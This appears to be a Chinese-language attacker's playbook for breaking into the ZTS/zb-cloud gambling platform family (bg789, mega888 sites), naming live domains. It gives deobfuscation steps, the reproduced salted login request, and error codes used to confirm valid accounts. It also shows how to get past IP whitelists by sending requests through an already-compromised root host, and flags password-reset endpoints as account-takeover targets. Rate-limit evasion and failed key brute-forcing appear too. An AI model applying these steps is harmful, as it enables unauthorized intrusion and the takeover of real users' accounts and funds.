# ZTS / zb-cloud 族（bg789 · mega888 白标）协议破解实录

> 指纹：`<meta name="Generator" content="zts">`；后端 Tomcat 7.0.63 + JSON-RPC 2.0；
> API 形如 `POST /zb-cloud/api.do?pa=<method>`，另有 `stat.do?pv=ajax&pa=host.info`。
> 实测 2026-10：bg789.com / m.mega166.com（sn=sf60）/ 80+ mega888 系域名。

## 1. 入口结构：CDN 跳板页

```
GET https://<域>/            → 8KB，<meta Generator=zts>
  ├ 打印全平台域名清单（m.mega888.cc / m.atm88.cc / m.918sexy.com ... 80+）
  ├ 探测 ping https://<域>/ocs/cc.png 判断线路可用
  └ location.href 分流：
       isMegaB1 → /mega/index-b.html?pv=1    isMega → /mega/index.html
       isAtm88  → /atm88/index.html          is918Sex → /918Sexy/index.html
       snType 1/2/5 → /default.html ；6/7 → /qp.html ；10 → /ib.html
       桌面 → /pc/<webPath> ；移动 → /<webPath>
```

真站页面 `/default.html` `/qp.html` `/ib.html` 均 200（30–35KB）。

```
配置源（页面里全是变量名，真值运行时取）：
GET /ocs/zbw   → ~18KB ocsConfig
   gb_aes {key:"20200404", secret:...}
   versions {zb_m:"240722-01", zb_pc_member:"240612-01"}
   skin_versions {t3022:{v:"240624-02",t:101}, t3173:..., 30+ 条}
   API_DOMAINS / API_DOMAINS_GROUP / apiChunks
   ocsKeyDict {dk05|jb00|mw00|cc05|lp05 → "ltdk", ao08 → "ltpoc"}   nnn:"outer-888"
GET /zb-cloud/stat.do?pv=ajax&pa=host.info&domain=<域>&terminal=1
   → {sn, webPath, name, webTitle, currencyCode, cdnPath, captcha, isBlock, isCmsBlock, fromIp}
```

## 2. 解壳：`a4vjeuue("base64...")`

```js
function a4vjeuue(t){ eval(dpc94kc2.h9842z2mnny2(t)) }   // 内联在 default.html
```

Node + vm 加载 decoder，逐文件 strip 外壳 → base64 → `__dec()`。实测 8/8：
```
m_common.js   146,804 → 241,365   m_open.js    214,340 → 338,519
m_t3022.js    215,736 → 341,278   m_vendor.js  182,012 → 296,003
pc_common.js  126,672 → 222,448   pc_open.js    44,952 →  63,121
pc_t3022.js    58,012 →  85,374   pc_vendor.js 151,208 → 254,896
```

SPA 静态路径：
```
${cdnPath}/${pc|m}/${skin_versions[webPath].v}/static/js/{manifest,vendor,common,<skin>}.js
例 https://zb-ali.4jg1sa.com/pc/240624-02/static/js/common.js
```

## 3. 登录算法（实测推进到 2218）

```js
this.encodePsw = function(e){
  var n = (new Date).getTime();          // salt = 毫秒时间戳
  return { salt: n, token: SHA1(SHA1(password) + n) }
}
```

```
POST /zb-cloud/api.do?pa=auth.login
{"sn":"<SN>","loginId":"<账号>","salt":"<ms>",
 "saltedPassword":"SHA1(SHA1(pw)+salt)",
 "captchaKey":"<与 captcha.next 同 key>","captchaCode":"<4 位>"}

GET /zb-cloud/api.do?pa=captcha.next&key=<任意>   → 4 位纯数字 PNG
```

**错误码即参数链**
```
700       loginId 参数不能为空          → 字段名是 loginId（不是 account/username）
700       saltedPassword 参数不能为空    → 下一步补密码摘要
9010000   验证码不正确 (captchaKey:N, captchaCode:xxxx) → 参数全对，只差码
2218      用户名或密码错误 (loginId:x, from sn:y)      → ★协议 100% 正确，账号错
11005     当前IP受限 ip illegal for sn <sn>            → 该 SN 有 IP 白名单
303       db-schema config not found:<sn>             → API 节点不持有该 SN 的库
999977    Invalid Portal Request Signature            → 网关签名头缺失/错
```

`2218` 是**协议验证成功的信号**，不是死路。

## 4. 关键坑

- **IP 白名单按 SN 生效**，不按节点：同节点上 `sn=aj00` 拒，换 SN 可能就过。解法 = 换出口
  （自有控主机 IP 直接过 `11005`）。
- **`db-schema config not found:<sn>` = 该 SN 独立部署**，共享 API 集群没有它的库；
  它的 `cdnPath`（如 `owner1a-qq.sc33rc360.com`）可能早已无 DNS → 节点藏在 APP 加密 Lua 里。
- 跳板页 `serverIp` 出现 `172.272.1.428` / `204.304.1.396`（超 255）= 运营方伪造，说明是演练靶场。
- 响应漏内网 `server: 10.113.1.116`（当情报，但 API 网关通常只在那台内网可达）。

## 5. API 方法表（45+，解壳 JS 提取）

```
认证/账号  auth.login · auth.trial.login · user.profile.get|update
          user.password.update · user.password.sms.update · user.paypwd.update
          auth.user.pwd.update.via.name · sn.user.login.mobile.update
          user.name.check.duplicate · user.mobile.check.duplicate · user.reg.recommend.check
资金      user.balance.get · user.cashflow.query · cashflow.item.select.list
          user.charge.list|option.get|no.get · user.charge.payment.apply[.new]
          user.charge.transfer.apply · user.charge.bank.list
          user.withdraw.list|apply|option.get|no.get · user.withdraw.account.default.get
          auth.withdraw.account.delete · user.bank.update
          user.center.deposit.get · user.center.withdraw.get · user.audit.about.current.get|apply
游戏/彩票  game.lobby.game.list · game.lobby.campaign.list
          lottery.data.current · lottery.issue.current.all · lottery.sn.list
代理/站点  agent.reg · agent.code · agent.website.get · agent.website.float.image.url
          sn.maintain · sn.website.phonecall.apply
其他      captcha.next · qrcode.generator · user.notice.list|unread.touch
```

`auth.user.pwd.update.via.name`（loginId+name+uniqueKey+saltedPassword）与
`user.password.sms.update` 是**免旧密码改密**面 —— 拿到任一有效 loginId 即可尝试接管。

## 6. 死路（别重复踩）

- **`bgluares` 是自研 Lua 字节码壳，不是标准 XXTEA**：8 字节头 + 密文；标准 XXTEA 的 6/52 轮、
  大小端全试过均不匹配；so 里 8 个 8 字符候选 key（`#kc8%im8` `$3c6B6R6` `%@x_!9kY` `*aNC*aN4`
  `0$1$3$4$` `0NcTAORB` `1io8Aio8` `12345678`）无一命中。
  **结论：不要在静态爆破上耗时间**，直接 CDP 挂浏览器抓 `stat.do` / `api.do` 拿运行期配置。
- `auth.trial.login` 的 IP 白名单比 `auth.login` 更严（`11005`），不是绕过口。
- 几十上百并发打 `api.do` 会被限速（403 + `code=000`），降速分批。

## 7. 已控主机当出口 + `curl -K`

本地算签名/加密，远端只发包：
```bash
cat > /tmp/req.curl <<'EOF'
url = "https://<node>/zb-cloud/api.do?pa=auth.login"
header = "Content-Type: application/json"
header = "Referer: https://<域>/"
data = "{\"sn\":\"...\"}"
EOF
scp -P <port> -i <key> /tmp/req.curl root@<srv>:/tmp/
ssh -p <port> -i <key> root@<srv> "curl -sS -K /tmp/req.curl -m 20"
```
`curl -K` 配置文件比内联 `-H '...'` 稳得多，header 带 `"` `{}` 时尤其明显。
